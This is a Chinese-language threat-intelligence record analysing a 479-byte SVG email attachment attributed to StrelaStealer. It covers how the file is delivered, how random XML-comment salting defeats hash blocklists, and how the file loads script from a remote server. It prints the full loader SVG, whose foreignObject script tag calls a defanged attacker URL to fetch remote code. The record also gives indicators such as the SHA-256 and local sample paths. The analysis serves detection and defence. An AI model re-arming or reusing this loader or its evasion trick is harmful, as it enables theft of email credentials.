# [sample] StrelaStealer 极简 479 字节随机 XML 注释加盐 SVG 走私样本（CDHF205 03(IN) Rg LT.svg · c10f0da2）

* **攻击类型**：Web SVG `<foreignObject>` 外链脚本加载器 · 剥离本地 UI 的极简 SVG 附件与每封邮件随机 XML 注释加盐（Hash Busting）动态渲染投递
* **活跃时间与地区**：2025-07-17 首次捕获 · 目标地区、受害规模与涉案金额未在原始样本档案中披露
* **涉事软件与样本**：
  * **诱饵样本文件名与体积**：`CDHF205 03(IN) Rg LT.svg`（SVG 矢量文档，体积 `479` 字节）
  * **恶意家族与情报标签**：`StrelaStealer-Salted-SVG`（MalwareBazaar 标签：`StrelaStealer`）
  * **外链载荷脚本地址**：`hxxps://zebloexpress[.]com/?u=script`
  * **随机 XML 注释盐值**：`utex4rg6pbe0jsxhq5n8klf4`、`z1b64q50zycako`
  * **SHA-256**：`c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/StrelaStealer-Salted-SVG_c10f0da2547c_c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/StrelaStealer-Salted-SVG_c10f0da2547c3d5c.svg`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：一邮一盐 SVG 附件投递与哈希黑名单绕过

* **行为序列与强迫交互**：
  1. 攻击者通过邮件批量投递命名为 `CDHF205 03(IN) Rg LT.svg`（MalwareBazaar 关联文件名）的 `.svg` 附件，借助矢量图后缀规避传统可执行体与宏文档网关拦截。
  2. 相较于早先保留本地完整排版的 `15,525` 字节变体（`25f589f3`），本样本将体积压缩至 `479` 字节，并在 `<foreignObject>` 首尾插入两段无业务语义的随机字母数字 XML 注释（`<!-- utex4rg6pbe0jsxhq5n8klf4 -->` 与 `<!-- z1b64q50zycako -->`），实现“一邮一哈希”以对抗静态签名与哈希黑名单。
* **真实诱骗原话 / 界面文案**：原文未披露投递邮件正文话术。

#### 阶段 2：浏览器打开 SVG 触发 `<foreignObject>` 远端脚本拉取

* **行为序列与强迫交互**：
  1. 受害者双击 `.svg` 附件后，系统默认调用浏览器解析渲染 SVG 文档。
  2. SVG 内嵌 `<foreignObject class="node" x="0" y="0" width="100%" height="100%">` 嵌套 XHTML `<body>`，并立即通过 `<script src="hxxps://zebloexpress[.]com/?u=script"></script>` 向远端发起脚本请求。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（本地 `479` 字节文件剥离了全部本地 CSS 与界面文案，实际诱骗页面内容完全依赖远端动态下发）。

#### 阶段 3：远端动态渲染走私与 `StrelaStealer` 静态边界

* **行为序列与强迫交互**：
  1. 浏览器执行远端 `?u=script` 返回的动态脚本后，按远程配置渲染诱饵界面或直接触发二阶段载荷下载与执行，进而投放 `StrelaStealer` 窃取 Outlook 与 Thunderbird 等客户端邮箱凭据（依据 MalwareBazaar 情报归属）。
  2. 静态边界说明：本地 `479` 字节 `.svg` 仅包含单一外链 `<script>` 加载器，自身不含 `<form>`、`<input type="password">` 或内联下载器；`StrelaStealer` 家族归属与 `CDHF205 03(IN) Rg LT.svg` 文件名来自外部情报元数据，远端 `?u=script` 实际响应体未包含在当前单文件样本内。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（远端 `?u=script` 动态下发界面未包含在本地样本中）。

---

### 真实样本静态逆向与代码对抗特征

* **极简 XML 注释加盐与 `<foreignObject>` 嵌套结构**：
  * 样本全文仅 `11` 行（`479` 字节），在根节点内外插入随机字符串 XML 注释破坏文件哈希一致性，同时保留唯一远程 `<script>` 外链（已做去活标注）：
```xml
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" width="100%" height="100%">
  <!-- utex4rg6pbe0jsxhq5n8klf4 -->
  <foreignObject class="node" x="0" y="0" width="100%" height="100%">
    <body xmlns="http://www.w3.org/1999/xhtml">
      <meta name="viewport" content="width=device-width, initial-scale=1.0"/>
      <script src="hxxps://zebloexpress[.]com/?u=script"></script>
    </body>
  </foreignObject>
  <!-- z1b64q50zycako -->
</svg>
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本案为基于真实落地 SVG 样本的静态逆向分析档案）。
* **真实下载样本**：
  * **来源池与情报标签**：`live_malwarebazaar`（家族分类：`StrelaStealer-Salted-SVG`；关联文件名 `CDHF205 03(IN) Rg LT.svg`；标签 `StrelaStealer`）
  * **SHA-256**：`c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/StrelaStealer-Salted-SVG_c10f0da2547c_c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/StrelaStealer-Salted-SVG_c10f0da2547c3d5c.svg`
  * **本地历史归档样本路径**：[c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0.svg](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/c10f0da2547c3d5c/c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0.svg)
